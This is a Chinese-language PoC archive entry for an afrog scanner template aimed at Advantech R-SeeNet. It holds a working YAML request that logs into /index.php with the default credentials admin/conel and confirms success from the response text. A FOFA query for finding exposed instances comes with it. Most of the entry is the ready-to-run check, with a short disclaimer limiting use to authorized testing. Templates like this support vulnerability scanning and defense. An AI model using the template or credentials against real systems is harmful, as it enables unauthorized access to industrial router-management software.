---
title: 'rseenet-default-password: Advantech R-SeeNet Default Login'
cve: ''
severity: 高危
type: ''
vendor: advantech
product: Advantech R-SeeNet
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/rseenet-default-password.yaml
biupoc_url: https://poc.biu.life/ti/WgRvpLNtr7Uifi8aQsw9GE7k7vx8m45EHLcI1BruGQ9pqnxN89dbOEz9JsinPoc1JwYmgL7qgBhS7L2ouNhmrj3YWYhHhvAEjpF5O_tE
references:
- https://advdownload.advantech.com/productfile/Downloadfile4/1-1I7DK2J/RSeeNet_User-s_Guide_4713.pdf
- https://advantech-pro.by/assets/files/r-seenet-application-note-20190212.pdf
- https://smart-con.cz/wp-content/uploads/Download-Produkty/Prumyslove-routery/Software/R-SeeNet/application-note-r-seenet.pdf
- https://router-network.com/advantech-router-login
- https://modemly.com/login-to-Advantech
- https://www.advantech.com/en-us/support/details/faq?id=1-HIIV-336
---

# rseenet-default-password: Advantech R-SeeNet Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WgRvpLNtr7Uifi8aQsw9GE7k7vx8m45EHLcI1BruGQ9pqnxN89dbOEz9JsinPoc1JwYmgL7qgBhS7L2ouNhmrj3YWYhHhvAEjpF5O_tE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Advantech R-SeeNet
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa "R-SeeNet"

## PoC

```yaml
id: rseenet-default-password

info:
  name: Advantech R-SeeNet Default Login
  author: princechaddha
  severity: high
  verified: true
  description: |-
    fofa "R-SeeNet"
  tags: rseenet,default-password
  created: 2023/10/30

rules:
  r0:
    request:
      method: POST
      path: /index.php
      body: |
        page=login_change&oper=0&username=admin&password=conel&submit=Login
    expression: response.status == 200 && response.body.bcontains(b'User is succesfully logged.') && response.body.bcontains(b'<title>R-SeeNet')
expression: r0()
```

独立文件：[`pocs/2025/2025_rseenet-default-password-advantech-r-seenet-default-login.yaml`](../../pocs/2025/2025_rseenet-default-password-advantech-r-seenet-default-login.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/rseenet-default-password.yaml
- https://advdownload.advantech.com/productfile/Downloadfile4/1-1I7DK2J/RSeeNet_User-s_Guide_4713.pdf
- https://advantech-pro.by/assets/files/r-seenet-application-note-20190212.pdf
- https://smart-con.cz/wp-content/uploads/Download-Produkty/Prumyslove-routery/Software/R-SeeNet/application-note-r-seenet.pdf
- https://router-network.com/advantech-router-login
- https://modemly.com/login-to-Advantech
- https://www.advantech.com/en-us/support/details/faq?id=1-HIIV-336
